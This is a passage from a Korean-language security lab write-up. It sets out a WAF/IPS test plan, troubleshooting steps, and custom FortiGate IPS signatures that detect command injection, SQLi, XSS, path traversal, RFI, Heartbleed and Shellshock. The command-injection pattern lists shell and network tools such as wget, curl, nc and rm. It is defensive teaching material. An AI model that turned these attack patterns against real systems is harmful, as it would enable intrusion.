| T02 | Kali → bWAPP 직접 | FortiGate에서 웹 접근 차단 | 미측정 | 정책 적중 로그 |
| T03 | Windows 7 → bWAPP 직접 | 호스트에서 웹 접근 차단 | 미측정 | iptables 카운터 |
| T04 | Windows 7 → WAF VIP | 정상 페이지 반환 | 미측정 | 응답 및 백엔드 로그 |
| T05 | WAF 경유 IDS 표식 | 관찰 구간의 Snort 경고 | 미측정 | SID·PCAP |
| T06 | WAF 경유 SQLi 입력 | 설정한 정책에 따른 탐지/차단 | 미측정 | 이벤트·Action·응답 |
| T07 | WAF 경유 XSS 입력 | 설정한 정책에 따른 탐지/차단 | 미측정 | 이벤트·브라우저 반응 |
| T08 | 탐지/차단 모드 비교 | 백엔드 전달 여부의 차이 확인 | 미측정 | 양쪽 로그·PCAP |

<b>\[캡처 16\]</b> 정상 요청과 WAF 이벤트<br /><b>\[캡처 17\]</b> SQLi 및 XSS 요청·이벤트 상세·응답<br /><b>\[캡처 18\]</b> 동일 시각의 FortiGate·FortiWeb·Snort·Apache 로그 대조

### 장애를 좁혀가는 순서

| 증상 | 우선 확인 |
| --- | --- |
| Kali에서 내부망으로 접근 불가 | eth0 주소, 내부망 정적 경로, FortiGate 정책 |
| 요청 SYN만 반복 | 목적지 리스너, 정책, 반환 경로 |
| WAF 주소에서 관리자 화면 표시 | 관리 IP/포트와 서비스 VIP/포트 구분 |
| WAF 접속 가능하지만 백엔드 오류 | Pool 멤버·Health Check·Apache·백엔드 ACL |
| WAF 경유 정상 요청까지 차단 | 실제 백엔드 출발 IP, 프록시 주소 보존 설정 |
| 내부 직접 접근이 계속 성공 | bWAPP 규칙 순서, 웹 포트 누락, 규칙 카운터 |
| Snort가 조용함 | 패킷 가시성 → 평문 여부 → 버전/룰 로딩 → 방향/내용 |
| WAF는 차단했는데 Snort 경고 없음 | 센서가 WAF 뒤에 있는지, 요청이 전달됐는지 |
| 여러 로그의 시각이 다름 | 장비 시간대와 NTP 동기화 |

실습 결과는 정상 요청, 직접 접근, 공격 요청으로 나눠 기록한다. 정상 요청에는 bWAPP 응답을, 직접 접근에는 FortiGate 정책 로그와 호스트 방화벽 카운터를, 공격 요청에는 FortiWeb 이벤트와 브라우저 응답을 첨부한다. 위 표의 실제 결과 칸에는 해당 테스트의 측정값과 캡처 번호를 채운다.

### 참고 자료

- [Fortinet — FortiWeb Virtual Server 구성](https://docs.fortinet.com/document/fortiweb/7.6.8/administration-guide/219671/configuring-virtual-servers-on-your-fortiweb)
- [Fortinet — HTTP Server Policy 및 Client Real IP](https://docs2.fortinet.com/document/fortiweb/7.6.5/administration-guide/201872/configuring-an-http-server-policy)
- [Fortinet — Virtual Server와 백엔드 직접 접근 우회](https://docs2.fortinet.com/document/fortiweb/7.6.6/cli-reference/264923/server-policy-vserver)
- [Snort 공식 문서·자료](https://snort.org/resources)
- [Snort 2 소스 문서 — 실행 옵션](https://sources.debian.org/src/snort/2.8.5.2-8/doc/USAGE)

실습 장비의 펌웨어 버전은 장비 정보 화면과 함께 기록한다. 아래 참고 문서는 객체 구성과 동작 설명을 확인할 때 사용한다.

F-SBID( --name "0.OS.Command.Injection"; --service HTTP; --flow from\_client; --pcre "/\[\\x3b\\x26\]\\s\*(whoami\|ls\|cat\|rm\|id\|wget\|curl\|nc\|bash\|sh\|php\|python)/i"; --context body; )<br />F-SBID( --name "0.SQL.Injection"; --service HTTP; --flow from\_client; --pcre "/(union\\s+select\|select\\s+.<i>\\s+from\|insert\\s+into\|update\\s+.</i>\\s+set\|or\\s+\\d=\\d)/i"; --context body; )<br />F-SBID( --name "0.XSS.Injection"; --service HTTP; --flow from\_client; --pcre "/(\<script\|javascript:\|onerror=\|onload=\|alert\\s\*\\()/i"; --context body; )<br />F-SBID( --name "0.CSRF.Referer.Check"; --service HTTP; --flow from\_client; --pcre "/Referer:\\s<i>https?:\\/\\/(?!example7777\\.com)/i"; --context header; )<br />F-SBID( --name "0.Path.Traversal"; --service HTTP; --flow from\_client; --pcre "/(\\.\\.\\/\|\\.\\.\\\\\|%2e%2e%2f)/i"; --context uri; )<br />F-SBID( --name "0.RFI.Attack"; --service HTTP; --flow from\_client; --pcre "/(https?\|ftp\|php):\\/\\/.+\\.(txt\|php\|conf\|dat)/i"; --context uri; )<br />F-SBID( --name "0.SSL.Heartbleed"; --protocol tcp; --service SSL; --flow from\_client; --pcre "/\\x18\\x03\[\\x00-\\x03\]\\x00\\x03\\x01/"; )<br />F-SBID( --name "0.SSL.POODLE.SSL3.0"; --protocol tcp; --service SSL; --flow from\_client; --pcre "/\^\\x16\\x03\\x00/"; )<br />F-SBID( --name "0.Bash.Shellshock"; --service HTTP; --flow from\_client; --pcre "/\\(\\)\\s</i>\\\{\\s\*:\\s\*\\x3b\\s\*\\\}\\s\*\\x3b/"; --context header; )
